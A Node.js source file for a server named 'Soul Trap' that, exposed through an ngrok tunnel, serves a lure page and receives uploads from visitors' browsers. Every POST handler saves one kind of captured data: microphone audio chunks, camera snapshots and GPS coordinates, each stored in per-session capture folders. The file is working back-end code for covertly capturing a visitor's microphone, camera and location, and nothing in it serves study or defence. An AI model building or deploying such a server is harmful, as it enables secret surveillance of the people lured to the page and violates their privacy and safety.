// ============================================================
// SOUL TRAP SERVER - WORKS WITH NGROK
// ============================================================

const http = require('http');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');

const PORT = 8080;
const CAPTURES_DIR = './captures';

// Create captures directory
if (!fs.existsSync(CAPTURES_DIR)) {
    fs.mkdirSync(CAPTURES_DIR, { recursive: true });
}

let sessionDir = null;
let audioFile = null;
let imageCount = 0;
let audioCount = 0;

function getSessionDir() {
    if (!sessionDir) {
        const sessionId = crypto.randomBytes(8).toString('hex');
        sessionDir = path.join(CAPTURES_DIR, `session_${sessionId}`);
        fs.mkdirSync(sessionDir, { recursive: true });
        audioFile = path.join(sessionDir, 'audio_continuous.webm');
        console.log(`\n📁 SESSION: ${sessionDir}\n`);
    }
    return sessionDir;
}

const server = http.createServer((req, res) => {
    // CORS for Ngrok
    res.setHeader('Access-Control-Allow-Origin', '*');
    res.setHeader('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');
    res.setHeader('Access-Control-Allow-Headers', 'Content-Type');
    
    if (req.method === 'OPTIONS') {
        res.writeHead(200);
        res.end();
        return;
    }
    
    // Serve index.html
    if (req.method === 'GET' && req.url === '/') {
        fs.readFile('./index.html', (err, data) => {
            if (err) {
                res.writeHead(404);
                res.end('File not found');
                return;
            }
            res.writeHead(200, { 'Content-Type': 'text/html' });
            res.end(data);
        });
        return;
    }
    
    // Handle POST
    if (req.method === 'POST' && req.url === '/') {
        let body = '';
        req.on('data', chunk => { body += chunk.toString(); });
        req.on('end', () => {
            const params = new URLSearchParams(body);
            const sessionDir = getSessionDir();
            
            // ===== AUDIO =====
            if (params.has('audio')) {
                const audioData = params.get('audio');
                try {
                    const buffer = Buffer.from(audioData, 'base64');
                    if (buffer.length > 0) {
                        // Save individual chunk
                        const chunkFile = path.join(sessionDir, `audio_${Date.now()}.webm`);
                        fs.writeFileSync(chunkFile, buffer);
                        
                        // Append to continuous file
                        fs.appendFileSync(audioFile, buffer);
                        
                        audioCount++;
                        console.log(`🎵 [AUDIO #${audioCount}] ${(buffer.length/1024).toFixed(1)}KB`);
                        
                        res.writeHead(200);
                        res.end('OK');
                        return;
                    }
                } catch (e) {
                    console.error('Audio error:', e);
                    res.writeHead(500);
                    res.end('Error');
                    return;
                }
            }
            
            // ===== IMAGE =====
            if (params.has('cat')) {
                const imageData = params.get('cat');
                try {
                    const base64Data = imageData.split(',')[1] || imageData;
                    const buffer = Buffer.from(base64Data, 'base64');
                    if (buffer.length > 1000) {
                        const imgFile = path.join(sessionDir, `camera_${Date.now()}.jpg`);
                        fs.writeFileSync(imgFile, buffer);
                        imageCount++;
                        console.log(`📷 [IMAGE #${imageCount}] ${(buffer.length/1024).toFixed(1)}KB`);
                        
                        res.writeHead(200);
                        res.end('OK');
                        return;
                    }
                } catch (e) {
                    console.error('Image error:', e);
                    res.writeHead(500);
                    res.end('Error');
                    return;
                }
            }
            
            // ===== LOCATION =====
            if (params.has('lat') && params.has('lon')) {
                try {
                    const lat = params.get('lat');
                    const lon = params.get('lon');
                    const acc = params.get('acc') || 'N/A';
                    const locFile = path.join(sessionDir, 'location.txt');
                    const entry = `[${new Date().toISOString()}] Lat: ${lat}, Lon: ${lon}, Acc: ${acc}m\n`;
                    fs.appendFileSync(locFile, entry);
                    console.log(`📍 [LOCATION] ${lat}, ${lon}`);
                    
                    res.writeHead(200);
                    res.end('OK');
                    return;
                } catch (e) {
                    console.error('Location error:', e);
                    res.writeHead(500);
                    res.end('Error');
                    return;
                }
            }
            
            res.writeHead(400);
            res.end('Bad Request');
        });
        return;
    }
    
    res.writeHead(404);
    res.end('Not Found');
});

server.listen(PORT, '0.0.0.0', () => {
    console.log(`\n🚀 SOUL TRAP SERVER`);
    console.log(`📍 http://localhost:${PORT}`);
    console.log(`📍 https://suitcase-hardness-stained.ngrok-free.dev`);
    console.log(`📁 Captures: ${CAPTURES_DIR}/\n`);
});

process.on('SIGINT', () => {
    console.log('\n🛑 Shutting down...');
    server.close(() => process.exit(0));
});
